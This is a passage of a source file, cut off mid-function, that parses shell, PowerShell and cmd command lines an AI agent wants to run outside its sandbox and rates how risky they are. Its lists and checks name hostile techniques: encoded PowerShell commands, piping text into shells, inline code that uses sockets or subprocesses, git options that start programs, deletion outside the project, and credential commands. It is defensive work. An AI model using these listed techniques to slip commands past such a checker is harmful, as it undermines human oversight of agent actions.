//! A look at a command line that is to run as the person, outside the
//! sandbox: the same question as in risk.sig, with stricter answers.
//!
//! Three things come out of it. `risk`: what the person should know, `none`
//! only for programs and first words on a list here. `always`: the line
//! destroys outside the project, publishes, rewrites history, changes the
//! system, or hides what it runs, and is asked at every level. `key`: the
//! program and its first word, what "Always allow" remembers; empty when the
//! line joins commands, holds text that is only made at run time, or can not
//! be judged.
//!
//! Every doubt goes towards asking. The reader is one for three shells, so it
//! takes some harmless lines apart in more pieces than the shell would.
const std = @import("std");
const risk = @import("risk.sig");
const mac = @import("risk_mac.sig");

const Risk = risk.Risk;

/// The names are the values of the tool's argument.
pub const Shell = enum { powershell, bash, cmd };

pub const Where = struct {
    /// The project's folder, a real absolute path. Empty: every absolute
    /// path lies outside.
    root: []const u8 = "",
    /// The command starts in the project's folder or below it.
    inside: bool = true,
    /// `.bash` is the shell of a Mac: read as risk_mac.sig reads it, with
    /// paths from "/" on.
    zsh: bool = @import("builtin").os.tag == .macos,
};

pub const key_max = 128;
/// Longer lines are not judged at all.
pub const max_line = 8192;

pub const Real = struct {
    risk: Risk = .none,
    always: bool = false,
    key_buf: [key_max]u8 = undefined,
    key_len: usize = 0,

    pub fn key(self: *const Real) []const u8 {
        return self.key_buf[0..self.key_len];
    }
};

pub fn ofReal(shell: Shell, text: []const u8, where: Where) Real {
    var j: Judge = .{ .root = std.mem.trimEnd(u8, where.root, "\\/"), .inside = where.inside, .zsh = where.zsh and shell == .bash };
    if (std.mem.findScalar(u8, text, 0) != null or risk.unseen(text)) j.refuse(.disguised);
    if (risk.sensitivePlace(text) or (j.zsh and mac.sensitive(text))) j.hit(.credentials);
    j.line(shell, text);
    var out: Real = .{ .risk = j.found, .always = j.always };
    const clear = j.found == .none or j.found == .unknown or (j.found == .remote and j.known);
    if (!j.no_key and !j.always and j.count == 1 and clear) {
        @memcpy(out.key_buf[0..j.key_len], j.key_buf[0..j.key_len]);
        out.key_len = j.key_len;
    }
    return out;
}

/// A script of a Mac's shell that runs in the sandbox, where nothing is the
/// project: the looser question of risk.sig, and only its answer.
pub fn ofBoxed(text: []const u8) Risk {
    var j: Judge = .{ .root = "", .inside = true, .zsh = true, .boxed = true };
    if (std.mem.findScalar(u8, text, 0) != null) j.hit(.disguised);
    if (mac.sensitive(text)) j.hit(.credentials);
    j.line(.bash, text);
    return j.found;
}

/// Programs that only build, test or look, by their first word.
pub const Known = struct {
    name: []const u8,
    fine: []const u8,
    /// Gets something from the network.
    gets: []const u8 = "",
    /// Gives something to others.
    gives: []const u8 = "",
};
pub const known_programs = [_]Known{
    .{ .name = "sig", .fine = "build test run fmt ast-check version env targets build-exe build-lib build-obj translate-c", .gets = "fetch" },
    .{ .name = "zig", .fine = "build test run fmt ast-check version env targets build-exe build-lib build-obj translate-c cc c++", .gets = "fetch" },
    .{ .name = "npm", .fine = "test t run start ls list explain", .gets = "install i ci add update outdated audit view", .gives = "publish unpublish deprecate dist-tag login logout token owner access" },
    .{ .name = "pnpm", .fine = "test t run start ls list why", .gets = "install i add update outdated audit", .gives = "publish login logout" },
    .{ .name = "yarn", .fine = "test run start list why build lint", .gets = "install add upgrade outdated audit", .gives = "publish login logout npm" },
    .{ .name = "bun", .fine = "test run build", .gets = "install add update", .gives = "publish" },
    .{ .name = "deno", .fine = "test check fmt lint", .gets = "add install cache", .gives = "publish deploy" },
    .{ .name = "cargo", .fine = "build b check c test t run r clippy fmt doc bench tree metadata", .gets = "add update fetch install", .gives = "publish yank owner login logout" },
    .{ .name = "go", .fine = "build test run vet fmt list doc", .gets = "get install" },
    .{ .name = "dotnet", .fine = "build test run format msbuild", .gets = "restore add tool", .gives = "nuget" },
    .{ .name = "mvn", .fine = "compile test package verify", .gets = "dependency:resolve", .gives = "deploy release:perform" },
    .{ .name = "gradle", .fine = "build test check tasks assemble", .gives = "publish" },
    .{ .name = "make", .fine = "all build test check" },
    .{ .name = "cmake", .fine = "-b -s --build --preset" },
    .{ .name = "pip", .fine = "list show freeze check", .gets = "install download" },
    .{ .name = "pip3", .fine = "list show freeze check", .gets = "install download" },
    .{ .name = "uv", .fine = "run", .gets = "sync add pip lock", .gives = "publish" },
};
/// Fine whatever follows; the places they name are looked at all the same.
pub const fine_programs = "pytest mypy ruff black flake8 pylint isort tsc eslint prettier jest vitest ninja ctest javac gcc g++ clang clang++ clang-format clang-tidy cl rustc rustfmt gofmt msbuild csc";
const more_tame = "test true false sleep basename dirname realpath file stat du df printenv seq jq rg less nl od strings cmp md5sum sha1sum sha256sum ulimit export unset :";
const fine_modules = "pytest unittest compileall py_compile mypy black ruff flake8 pylint isort doctest json.tool venv";
pub const shells = "bash sh zsh dash ksh";
pub const interpreters = "node perl ruby php lua osascript";
/// These start what stands behind them.
const carriers = "xargs env nohup nice timeout stdbuf start call forfiles if for start-process saps start-job sajb start-threadjob parallel watch";
const destroyers = "rm rmdir rd del erase unlink shred sdelete truncate robocopy remove-item ri clear-content clc clear-item cli";
const writers = "set-content add-content ac out-file tee-object tee copy-item copy cp cpi move-item move mv mi rename-item ren rni rename xcopy new-item ni md mkdir touch ln install tar unzip expand-archive export-csv epcsv";
/// Of those, only the last place is written.
const copiers = "copy-item copy cp cpi xcopy ln";
const walkers = "cd chdir pushd popd push-location pop-location set-location sl";
pub const speakers = "echo rem title printf write-output write write-host write-warning write-error write-verbose write-debug write-information write-progress";
/// What code given on the line may not hold unseen.
const inline_marks = [_][]const u8{ "rmtree", "remove", "unlink", "rmsync", "rmdir", "delete", "system", "popen", "child_process", "subprocess", "spawn", "exec", "eval", "shutil", "import(", "__import__", "winreg", "ctypes", "http", "socket" };
/// Options of git that name a program to start.
const git_starters = [_][]const u8{ "--exec", "--upload-pack", "--receive-pack", "--ext-diff", "--open-files", "-O", "--extcmd" };

pub const Word = struct {
    text: []const u8 = "",
    quoted: bool = false,
    /// A part of it is only known at run time.
    made: bool = false,
    /// A pattern for names of files (only read so on a Mac).
    glob: bool = false,
};

pub const Judge = struct {
    root: []const u8,
    inside: bool,
    found: Risk = .none,
    always: bool = false,
    no_key: bool = false,
    known: bool = false,
    /// An earlier part of the line went to another folder.
    moved: bool = false,
    depth: u8 = 0,
    count: usize = 0,
    key_buf: [key_max]u8 = undefined,
    key_len: usize = 0,
    /// A Mac's shell: see risk_mac.sig.
    zsh: bool = false,
    boxed: bool = false,
    /// The command reads text that stands in the line, and as what.
    body: bool = false,
    use: mac.Use = .text,

    pub fn hit(j: *Judge, r: Risk) void {
        j.found = risk.worst(j.found, r);
    }
    pub fn refuse(j: *Judge, r: Risk) void {
        j.hit(r);
        j.always = true;
        j.no_key = true;
    }

    // ── Reading ──

    /// A line, or one that stands inside another.
    pub fn line(j: *Judge, shell: Shell, s: []const u8) void {
        if (j.zsh and shell == .bash) return mac.line(j, s);
        if (j.depth == 4 or s.len > max_line) return j.refuse(.disguised);
        j.depth += 1;
        defer j.depth -= 1;
        var buf: [max_line]u8 = undefined;
        var words: [96]Word = undefined;
        var used: usize = 0;
        var n: usize = 0;
        var i: usize = 0;
        var target: enum { none, reads, writes } = .none;
        // How the part began: after a pipe, or behind PowerShell's "&".
        var piped = false;
        var called = false;
        while (true) {
            const c: u8 = if (i < s.len) s[i] else '\n';
            if (c == ' ' or c == '\t' or c == '\r' or c == 0x0b or c == 0x0c or (c == ',' and shell != .bash) or (c == ';' and shell == .cmd)) {
                i += 1;
                continue;
            }
            // "&>" of bash.
            if (c == '&' and shell == .bash and i + 1 < s.len and s[i + 1] == '>') {
                i += 1;
                continue;
            }
            if (c == '\n' or c == '&' or splits(shell, c)) {
                const double = i + 1 < s.len and s[i + 1] == c;
                if (n > 0) j.part(shell, words[0..n], piped, called) else if (called and c != '\n') j.refuse(.disguised);
                n = 0;
                used = 0;
                target = .none;
                if (i >= s.len) break;
                piped = c == '|' and !double;
                called = c == '&' and !double and shell == .powershell;
                if (c == '(' or c == ')' or c == '{' or c == '}') j.no_key = true;
                i += if (double and (c == '&' or c == '|')) 2 else 1;
                continue;
            }
            if (c == '<' or c == '>') {
                // PowerShell's "<# ... #>".
                if (shell == .powershell and c == '<' and i + 1 < s.len and s[i + 1] == '#') return j.refuse(.disguised);
                if (c == '<' and i + 1 < s.len and s[i + 1] == '<') {
                    // The text below the line is taken for commands: that can
                    // only ask more.
                    j.no_key = true;
                    j.hit(.disguised);
                }
                while (i < s.len and (s[i] == '<' or s[i] == '>' or s[i] == '|')) i += 1;
                if (i + 1 < s.len and s[i] == '&' and (std.ascii.isDigit(s[i + 1]) or s[i + 1] == '-')) i += 2 else target = if (c == '<') .reads else .writes;
                continue;
            }
            if (c == '#' and shell != .cmd) {
                i = std.mem.findScalarPos(u8, s, i, '\n') orelse s.len;
                continue;
            }
            // "$x = ...": what follows is a command or a value.
            if (c == '=' and shell == .powershell and n == 1 and words[0].text.len > 0 and words[0].text[0] == '$') {
                n = 0;
                used = 0;
                j.no_key = true;
                i += 1;
                continue;
            }
            // A word.
            const start = used;
            const from = i;
            var w: Word = .{};
            var quote: u8 = 0;
            while (i < s.len) {
                const x = s[i];
                if (quote == 0) {
                    if (x <= ' ' or x == '&' or x == '<' or x == '>' or splits(shell, x) or (x == ',' and shell != .bash) or (x == ';' and shell == .cmd)) break;
                    if (shell == .powershell and x == '=' and n == 0 and used > start and buf[start] == '$') break;
                    if (shell == .powershell and x == '@' and i + 1 < s.len and (s[i + 1] == '\'' or s[i + 1] == '"')) {
                        // A text of several lines, up to a line that begins
                        // with its end.
                        const q = s[i + 1];
                        const end = std.mem.findPos(u8, s, i + 2, &.{ '\n', q, '@' }) orelse return j.refuse(.disguised);
                        const body = s[i + 2 .. end];
                        if (q == '"' and std.mem.findAny(u8, body, "$`") != null) {
                            w.made = true;
                            if (std.mem.find(u8, body, "$(") != null) j.refuse(.disguised);
                        }
                        @memcpy(buf[used..][0..body.len], body);
                        used += body.len;
                        w.quoted = true;
                        i = end + 3;
                        continue;
                    }
                    if (x == '"' or (x == '\'' and shell != .cmd)) {
                        quote = x;
                        w.quoted = true;
                        i += 1;
                        continue;
                    }
                    if (x == escape(shell)) {
                        i += 1;
                        if (i + 1 < s.len and s[i] == '\r' and s[i + 1] == '\n') i += 1;
                        if (i < s.len) {
                            if (s[i] != '\n') {
                                buf[used] = s[i];
                                used += 1;
                            }
                            i += 1;
                        }
                        continue;
                    }
                } else {
                    if (x == quote) {
                        if (shell == .powershell and i + 1 < s.len and s[i + 1] == quote) {
                            buf[used] = quote;
                            used += 1;
                            i += 2;
                            continue;
                        }
                        quote = 0;
                        i += 1;
                        continue;
                    }
                    if (quote == '"' and i + 1 < s.len and ((shell == .powershell and x == '`') or (shell == .bash and x == '\\' and std.mem.findScalar(u8, "$`\"\\\n", s[i + 1]) != null))) {
                        buf[used] = s[i + 1];
                        used += 1;
                        i += 2;
                        continue;
                    }
                }
                if (shell == .bash and x == '`' and quote != '\'') {
                    const end = std.mem.findScalarPos(u8, s, i + 1, '`') orelse return j.refuse(.disguised);
                    w.made = true;
                    j.nested(shell, s[i + 1 .. end]);
                    i = end + 1;
                    continue;
                }
                if (x == '$' and quote != '\'' and shell != .cmd and i + 1 < s.len) {
                    const y = s[i + 1];
                    buf[used] = '$';
                    used += 1;
                    i += 1;
                    if (y == '(') {
                        w.made = true;
                        i = j.inner(shell, s, i + 1);
                    } else if (shell == .bash and y == '\'') {
                        // Letters given by their numbers.
                        j.refuse(.disguised);
                    } else if (y == '{') {
                        const close = std.mem.findScalarPos(u8, s, i, '}') orelse return j.refuse(.disguised);
                        if (std.mem.findAny(u8, s[i..close], "(`") != null) j.refuse(.disguised);
                        w.made = true;
                        i = close + 1;
                    } else if (std.mem.findScalar(u8, "@*#!-?", y) != null or risk.isWord(y)) {
                        var end = i;
                        while (end < s.len and risk.isWord(s[end])) end += 1;
                        if (!(shell == .powershell and tameVariable(s[i..end]))) w.made = true;
                    }
                    continue;
                }
                if (shell == .cmd and x == '%' and (used == start or std.mem.findScalarPos(u8, s, i + 1, '%') != null)) w.made = true;
                buf[used] = x;
                used += 1;
                i += 1;
            }
            if (quote != 0) j.refuse(.disguised);
            if (i == from) {
                i += 1;
                continue;
            }
            w.text = buf[start..used];
            if (w.made) j.no_key = true;
            // PowerShell: the call of a method.
            if (shell == .powershell and !w.quoted and i < s.len and s[i] == '(' and std.mem.findScalar(u8, w.text, '.') != null and !reads(w.text)) j.refuse(.disguised);
            if (target != .none) {
                j.redirect(shell, w, target == .writes);
                target = .none;
                continue;
            }
            // "2>" and "*>": which stream, not a word.
            if (i < s.len and s[i] == '>' and !w.quoted and (std.mem.eql(u8, w.text, "*") or number(w.text))) continue;
            if (n == words.len) {
                j.refuse(.unknown);
                n = 0;
            }
            words[n] = w;
            n += 1;
        }
    }
    fn nested(j: *Judge, shell: Shell, s: []const u8) void {
        j.no_key = true;
        j.line(shell, s);
    }
    /// The command in "$( ... )", from behind the bracket; where it ends.
    fn inner(j: *Judge, shell: Shell, s: []const u8, from: usize) usize {
        var i = from;
        var level: usize = 1;
        var quote: u8 = 0;
        while (i < s.len) : (i += 1) {
            const c = s[i];
            if (quote != '\'' and c == escape(shell)) {
                i += 1;
                continue;
            }
            if (quote != 0) {
                if (c == quote) quote = 0;
                continue;
            }
            switch (c) {
                '\'', '"' => quote = c,
                '(' => level += 1,
                ')' => {
                    level -= 1;
                    if (level > 0) continue;
                    const text = s[from..i];
                    // Here a bracket or a quote may not mean what it seems.
                    if (std.mem.findScalar(u8, text, '#') != null or std.mem.find(u8, text, "case") != null) j.refuse(.disguised);
                    j.nested(shell, text);
                    return i + 1;
                },
                else => {},
            }
        }
        j.refuse(.disguised);
        return s.len;
    }

    // ── Judging ──

    /// One command with its words.
    pub fn part(j: *Judge, shell: Shell, all: []const Word, piped_: bool, called: bool) void {
        j.count += 1;
        var w = all;
        var piped = piped_;
        const zsh = j.zsh and shell == .bash;
        if (zsh) w = mac.front(j, all, &piped) orelse return;
        var room: [key_max]u8 = undefined;
        while (w.len > 0 and !zsh) {
            const first = w[0].text;
            // A keyword, or a value given for this command only.
            const word = lower(first, &room) orelse break;
            if (shell == .powershell and piped and risk.among("foreach-object % foreach", word)) {
                // "% Delete" calls that method of everything that comes.
                for (w[1..]) |x| if (x.text.len > 0 and x.text[0] != '-') return j.refuse(.disguised);
            }
            const skip = !w[0].quoted and switch (shell) {
                .bash => risk.among("if then else elif do while until ! time command builtin in", word),
                .powershell => risk.among("if elseif else while for foreach do until try catch finally switch return begin process end param function in trap throw exit", word),
                .cmd => risk.among("do else", word),
            };
            if (!skip) {
                if (shell != .bash or w[0].quoted or !assignment(first)) break;
                j.hit(.unknown);
            }
            j.no_key = true;
            w = w[1..];
        }
        if (w.len == 0) return;
        var p = w[0];
        if (shell == .cmd) p.text = std.mem.trimStart(u8, p.text, "@");
        if (p.text.len == 0) return j.refuse(.disguised);
        if (shell == .powershell and !called) {
            // A value, not a command: "$x", "[math]::Pi", what stands behind
            // "(...)" as in ".Path.Length".
            if (p.text[0] == '$' or tameType(p.text) or member(p.text)) {
                j.no_key = true;
                for (w[1..], 1..) |x, k| {
                    // (what something is compared with is no path)
                    if (!compares(w[k - 1])) j.place(shell, x);
                    if (std.mem.endsWith(u8, x.text, "=") and k + 1 < w.len) return j.part(shell, w[k + 1 ..], piped, false);
                }
                return;
            }
            if (p.text[0] == '[') return j.refuse(.disguised);
            if (p.quoted or p.text[0] == '-' or numbers(p.text)) {
                j.no_key = true;
                for (w[1..]) |x| j.place(shell, x);
                return;
            }
        }
        if (p.made or p.glob or p.text[0] == '$' or std.mem.eql(u8, p.text, ".")) return j.refuse(.disguised);
        const at = if (std.mem.findLastAny(u8, p.text, "\\/")) |k| k + 1 else 0;
        var name = lower(std.mem.trimEnd(u8, p.text[at..], " ."), &room) orelse return j.refuse(.unknown);
        for ([_][]const u8{ ".exe", ".cmd", ".bat", ".com", ".ps1" }) |end| if (std.mem.endsWith(u8, name, end)) {
            name = name[0 .. name.len - end.len];
            break;
        };
        const args = w[1..];
        j.remember(p, args, name);
        j.program(shell, name, at != 0 and !(zsh and mac.ofSystem(p.text)), args, piped);
    }

    fn remember(j: *Judge, p: Word, args: []const Word, name: []const u8) void {
        j.key_len = 0;
        const module = args.len > 1 and risk.among("python python3 py", name) and std.mem.eql(u8, args[0].text, "-m");
        const n: usize = if (module) 2 else @min(args.len, 1);
        var good = j.keep(p.text, true);
        for (args[0..n]) |a| {
            if (good) good = j.keep(a.text, false);
        }
        if (good) return;
        j.no_key = true;
        j.key_len = 0;
    }
    fn keep(j: *Judge, text: []const u8, fold: bool) bool {
        const gap: usize = if (j.key_len > 0) 1 else 0;
        if (text.len == 0 or j.key_len + gap + text.len > key_max) return false;
        for (text) |c| if (!std.ascii.isAlphanumeric(c) and std.mem.findScalar(u8, "-_./\\:+@=", c) == null) return false;
        if (gap == 1) j.key_buf[j.key_len] = ' ';
        for (text, j.key_buf[j.key_len + gap ..][0..text.len]) |c, *o| o.* = if (fold) std.ascii.toLower(c) else c;
        j.key_len += gap + text.len;
        return true;
    }

    fn program(j: *Judge, shell: Shell, name: []const u8, by_path: bool, args: []const Word, piped: bool) void {
        if (j.zsh and shell == .bash and mac.program(j, name, by_path, args, piped)) return;
        if (!by_path and risk.among(speakers, name)) {
            for (args) |a| if (a.made) j.hit(.disguised);
            return;
        }
        if (risk.among(shells, name)) return j.startsShell(.bash, args, piped);
        if (risk.among("powershell pwsh", name)) return j.startsShell(.powershell, args, piped);
        if (std.mem.eql(u8, name, "cmd")) return j.startsShell(.cmd, args, piped);
        for (args) |a| j.place(shell, a);
        if (std.mem.eql(u8, name, "git")) return j.git(shell, args);
        if (std.mem.eql(u8, name, "gh")) return j.gh(args);
        if (risk.among(walkers, name)) {
            for (args) |a| if (a.made or std.mem.eql(u8, a.text, "-") or j.outside(shell, a.text)) {
                j.moved = true;
            };
            if (args.len == 0 or std.mem.startsWith(u8, name, "pop")) j.moved = true;
            return;
        }
        if (risk.among(carriers, name)) {
            j.no_key = true;
            j.hit(if (std.mem.startsWith(u8, name, "start")) .disguised else .unknown);
            if (args.len > 0 and args[0].made) return j.refuse(.disguised);
            for (args, 0..) |a, k| if (dangerous(a.text)) return j.part(shell, args[k..], piped or std.mem.eql(u8, name, "xargs"), true);
            return;
        }
        if (risk.among(destroyers, name)) return j.destroys(shell, args, piped);
        if (std.mem.eql(u8, name, "find") and shell != .cmd) return j.finds(shell, args);
        if (risk.among(writers, name)) return j.writes(shell, name, args);
        if (risk.among("python python3 py", name)) return j.python(args, piped);
        if (risk.among(interpreters, name)) {
            for (args) |a| if (risk.among("-e -p -pe -ne -r -E --eval --print", a.text) or std.mem.startsWith(u8, a.text, "--eval=")) return j.code(args);
            if (args.len == 1 and risk.among("-v --version --test", args[0].text)) return;
            if (args.len == 0 and piped) return j.refuse(.disguised);
            return j.hit(.unknown);
        }
        if (by_path) {
            // A file of that name anywhere: only the names of the worst count.
            const r = risk.lookup(risk.programs, name) orelse return j.hit(.unknown);
            return if (r == .remote or r == .disguised) j.hit(r) else j.refuse(r);
        }
        if (risk.among(fine_programs, name)) return;
        for (&known_programs) |*k| if (std.mem.eql(u8, k.name, name)) return j.byFirstWord(k, args);
        if (shell == .powershell) {
            if (risk.lookup(risk.cmdlets, name)) |r| {
                if (r == .remote) return j.hit(r);
                if (risk.among("import-module ipmo", name)) return j.hit(.unknown);
                return j.refuse(r);
            }
            if (risk.among(risk.tame_cmdlets, name)) return;
        }
        if (std.mem.startsWith(u8, name, "mkfs")) return j.refuse(.destructive);
        if (risk.lookup(risk.programs, name)) |r| {
            if (r == .remote) return j.hit(r);
            if (risk.among("sed awk gawk", name)) return j.hit(.unknown);
            if (risk.among("chmod chown attrib mklink", name)) {
                j.hit(r);
                for (args) |a| if (a.made or (!option(shell, a.text) and j.outside(shell, a.text))) j.refuse(r);
                return;
            }
            return j.refuse(r);
        }
        if (risk.among(risk.tame, name) or risk.among(more_tame, name)) return;
        j.hit(.unknown);
    }

    pub fn byFirstWord(j: *Judge, k: *const Known, args: []const Word) void {
        if (args.len == 0) return j.hit(.unknown);
        var room: [key_max]u8 = undefined;
        const first = lower(args[0].text, &room) orelse return j.hit(.unknown);
        if (args.len == 1 and risk.among("--version -v --help -h help version", first)) return;
        // The word that counts may stand behind an option.
        for (args) |a| if (amongAny(k.gives, a.text)) return j.refuse(.remote);
        if (amongAny(k.fine, first)) return;
        if (!amongAny(k.gets, first)) return j.hit(.unknown);
        j.known = true;
        j.hit(.remote);
    }

    pub fn python(j: *Judge, args: []const Word, piped: bool) void {
        if (args.len == 0 and piped) return j.refuse(.disguised);
        for (args, 0..) |a, k| {
            const t = a.text;
            if (t.len == 0 or t[0] != '-') break;
            if (std.mem.eql(u8, t, "-")) return j.refuse(.disguised);
            if (std.mem.eql(u8, t, "-m")) {
                if (k + 1 == args.len) break;
                const module = args[k + 1].text;
                if (risk.among(fine_modules, module)) return;
                if (!std.mem.eql(u8, module, "pip")) return j.hit(.unknown);
                j.known = true;
                return j.hit(.remote);
            }
            // "-c", also behind other letters.
            if (t[1] != '-' and std.mem.findScalar(u8, t, 'c') != null) return j.code(args);
            if (risk.among("-V --version", t)) return;
        }
        j.hit(.unknown);
    }
    /// A program text on the line itself.
    pub fn code(j: *Judge, args: []const Word) void {
        j.no_key = true;
        j.hit(.disguised);
        for (args) |a| {
            if (a.made) return j.refuse(.disguised);
            for (inline_marks) |mark| if (risk.holds(a.text, mark)) return j.refuse(.disguised);
        }
    }

    fn startsShell(j: *Judge, shell: Shell, args: []const Word, piped: bool) void {
        j.no_key = true;
        var k: usize = 0;
        while (k < args.len) : (k += 1) {
            if (args[k].made) return j.refuse(.disguised);
            var room: [key_max]u8 = undefined;
            const t = lower(args[k].text, &room) orelse {
                // A long word without an option before it: a command.
                if (shell == .powershell) return j.given(.powershell, args[k..]);
                return j.refuse(.disguised);
            };
            if (t.len == 0) continue;
            const opt = std.mem.trimStart(u8, t, "-/");
            const is_option = opt.len < t.len;
            switch (shell) {
                .bash => {
                    if (std.mem.eql(u8, t, "-") or std.mem.eql(u8, t, "-s")) return j.refuse(.disguised);
                    // A file with commands.
                    if (!is_option or t[0] == '/') return j.hit(.unknown);
                    if (std.mem.startsWith(u8, t, "--") or std.mem.findScalar(u8, opt, 'c') == null) continue;
                    if (k + 1 >= args.len or args[k + 1].made) return j.refuse(.disguised);
                    return j.nested(.bash, args[k + 1].text);
                },
                .powershell => {
                    if (!is_option) return j.given(.powershell, args[k..]);
                    if (opt.len == 0 or std.mem.startsWith(u8, "encodedcommand", opt) or std.mem.eql(u8, opt, "ec")) return j.refuse(.disguised);
                    if (std.mem.startsWith(u8, "command", opt)) return j.given(.powershell, args[k + 1 ..]);
                    if (std.mem.startsWith(u8, "file", opt)) return j.hit(.unknown);
                    if (std.mem.startsWith(u8, "noprofile", opt) or std.mem.startsWith(u8, "nologo", opt) or std.mem.startsWith(u8, "noninteractive", opt)) continue;
                    if (!std.mem.startsWith(u8, "executionpolicy", opt) and !std.mem.eql(u8, opt, "ep")) return j.refuse(.disguised);
                    k += 1;
                },
                .cmd => {
                    if (!is_option) return j.refuse(.disguised);
                    if (opt.len == 0 or std.mem.findScalar(u8, "ckr", opt[0]) == null) continue;
                    if (opt.len > 1) return j.refuse(.disguised);
                    return j.given(.cmd, args[k + 1 ..]);
                },
            }
        }
        // It reads its commands from somewhere else.
        if (piped) j.refuse(.disguised) else j.hit(.unknown);
    }
    /// Words that another shell reads again.
    fn given(j: *Judge, shell: Shell, rest: []const Word) void {
        if (rest.len == 0) return j.refuse(.disguised);
        for (rest) |a| if (a.made) return j.refuse(.disguised);
        if (rest.len == 1) return j.nested(shell, rest[0].text);
        for (rest) |a| if (std.mem.findAny(u8, a.text, "&|<>^%;$`(){}\n\"") != null) return j.refuse(.disguised);
        j.part(shell, rest, false, true);
    }

    pub fn destroys(j: *Judge, shell: Shell, args: []const Word, piped: bool) void {
        j.hit(.destructive);
        j.no_key = true;
        var n: usize = 0;
        for (args) |a| {
            const t = a.text;
            if (option(shell, t)) {
                // "-Path:x"
                if (std.mem.findScalar(u8, t, ':') != null or j.outside(shell, t)) j.always = true;
                continue;
            }
            n += 1;
            if (a.made or t.len == 0 or t[0] == '$' or j.moved or !j.inside or j.outside(shell, t) or j.isRoot(t)) j.always = true;
            // The project's history can not be made again.
            if (risk.holds(t, "\\.git")) j.always = true;
        }
        if (n == 0 or piped) j.always = true;
    }

    fn finds(j: *Judge, shell: Shell, args: []const Word) void {
        for (args, 0..) |a, k| {
            if (std.mem.eql(u8, a.text, "-delete")) {
                j.destroys(shell, args[0..k], false);
                // Which of them, only its conditions tell.
                j.always = true;
                return;
            }
            if (risk.among("-exec -execdir -ok -okdir", a.text)) {
                j.no_key = true;
                j.hit(.unknown);
                return j.part(shell, args[k + 1 ..], true, true);
            }
            if (std.mem.startsWith(u8, a.text, "-fprint") or std.mem.startsWith(u8, a.text, "-fls")) j.hit(.unknown);
        }
    }

    pub fn writes(j: *Judge, shell: Shell, name: []const u8, args: []const Word) void {
        // With named arguments any of them may be the place that is written.
        var last: usize = 0;
        var named = false;
        for (args, 0..) |a, k| {
            if (option(shell, a.text)) named = named or shell == .powershell else last = k;
        }
        const copies = risk.among(copiers, name) and !named;
        for (args, 0..) |a, k| {
            if (option(shell, a.text)) {
                if (risk.holds(a.text, "exec") or risk.holds(a.text, "command")) j.hit(.disguised);
                if (j.outside(shell, a.text)) j.refuse(.outside);
                continue;
            }
            if (copies and k != last) continue;
            if (a.made or j.moved or !j.inside or j.outside(shell, a.text)) j.refuse(.outside);
            j.hit(j.ofWrite(a.text));
        }
        if (j.moved) j.refuse(.outside);
    }

    fn git(j: *Judge, shell: Shell, args: []const Word) void {
        var k: usize = 0;
        while (k < args.len and args[k].text.len > 0 and args[k].text[0] == '-') {
            const t = args[k].text;
            j.no_key = true;
            if (std.mem.eql(u8, t, "-C") or std.mem.eql(u8, t, "--git-dir") or std.mem.eql(u8, t, "--work-tree")) {
                if (k + 1 < args.len and j.outside(shell, args[k + 1].text)) j.moved = true;
                k += 1;
            } else if (std.mem.eql(u8, t, "-c")) {
                // A setting can name a program.
                j.hit(.disguised);
                k += 1;
            } else if (std.mem.startsWith(u8, t, "--exec-path") or std.mem.startsWith(u8, t, "--config-env")) {
                j.hit(.disguised);
            } else if (j.outside(shell, t)) j.moved = true;
            k += 1;
        }
        if (k >= args.len) return;
        if (args[k].made) return j.refuse(.disguised);
        const sub = args[k].text;
        const rest = args[k + 1 ..];
        for (rest) |a| for (git_starters) |mark| if (std.mem.startsWith(u8, a.text, mark)) j.hit(.disguised);
        if (risk.among("push send-email send-pack", sub)) return j.refuse(.remote);
        if (risk.among("rebase filter-branch filter-repo update-ref replace fast-import svn p4 symbolic-ref", sub)) return j.refuse(.destructive);
        if (std.mem.eql(u8, sub, "commit")) {
            if (asked(rest, "--amend", 4)) j.refuse(.destructive);
            return;
        }
        if (std.mem.eql(u8, sub, "reflog")) {
            if (rest.len > 0 and risk.among("expire delete drop", rest[0].text)) j.refuse(.destructive);
            return;
        }
        if (risk.among("reset clean checkout restore rm gc prune", sub)) {
            if (std.mem.eql(u8, sub, "checkout") and rest.len == 2 and std.mem.eql(u8, rest[0].text, "-b")) return;
            // Outside the project it is as final as deleting.
            if (j.moved or !j.inside or (std.mem.eql(u8, sub, "reset") and asked(rest, "--hard", 3))) j.refuse(.destructive);
            return j.hit(.destructive);
        }
        if (risk.among("branch tag", sub)) {
            for (rest) |a| if (risk.among("-d -D -m -M -f -c -C -dr -Dr -rd --move --force --copy", a.text) or (a.text.len > 3 and std.mem.startsWith(u8, "--delete", a.text))) j.hit(.destructive);
            return;
        }
        if (std.mem.eql(u8, sub, "stash")) {
            if (rest.len > 0 and risk.among("drop clear", rest[0].text)) j.hit(.destructive);
            return;
        }
        if (std.mem.eql(u8, sub, "switch")) {
            if (asked(rest, "--force", 3) or asked(rest, "--discard-changes", 4) or asked(rest, "-f", 2) or asked(rest, "-C", 2)) j.hit(.destructive);
            return;
        }
        if (std.mem.eql(u8, sub, "worktree") and rest.len == 1 and std.mem.eql(u8, rest[0].text, "list")) return;
        if (std.mem.eql(u8, sub, "remote") and (rest.len == 0 or (rest.len == 1 and std.mem.eql(u8, rest[0].text, "-v")))) return;
        if (std.mem.eql(u8, sub, "config")) {
            // Every later git obeys a setting, hooks and aliases too.
            if (rest.len == 0 or !risk.among("--get --get-all --get-regexp --list -l list get", rest[0].text)) j.hit(.runs_later);
            return;
        }
        if (risk.among("fetch pull clone ls-remote submodule", sub)) {
            j.known = true;
            return j.hit(.remote);
        }
        if (risk.among("status log diff show blame grep ls-files ls-tree rev-parse rev-list describe shortlog add init mv cat-file diff-tree merge-base merge cherry-pick revert apply check-ignore count-objects help version name-rev whatchanged range-diff cherry", sub)) return;
        j.hit(.unknown);
    }

    fn gh(j: *Judge, args: []const Word) void {
        if (args.len == 1 and risk.among("--version version --help help status", args[0].text)) return;
        if (args.len < 2) return j.refuse(.remote);
        if (risk.among("auth secret ssh-key gpg-key variable", args[0].text)) return j.refuse(.credentials);
        if (!risk.among("pr issue run release repo workflow label", args[0].text) or !risk.among("list view status diff checks watch", args[1].text)) return j.refuse(.remote);
        j.known = true;
        j.hit(.remote);
    }

    pub fn redirect(j: *Judge, shell: Shell, w: Word, out: bool) void {
        for ([_][]const u8{ "nul", "$null", "/dev/null" }) |t| if (std.ascii.eqlIgnoreCase(w.text, t)) return;
        if (j.zsh) for ([_][]const u8{ "/dev/stdout", "/dev/stderr", "/dev/tty" }) |t| if (std.mem.eql(u8, w.text, t)) return;
        if (!out) return j.place(shell, w);
        if (w.made or w.text.len == 0 or j.moved or !j.inside or j.outside(shell, w.text)) return j.refuse(.outside);
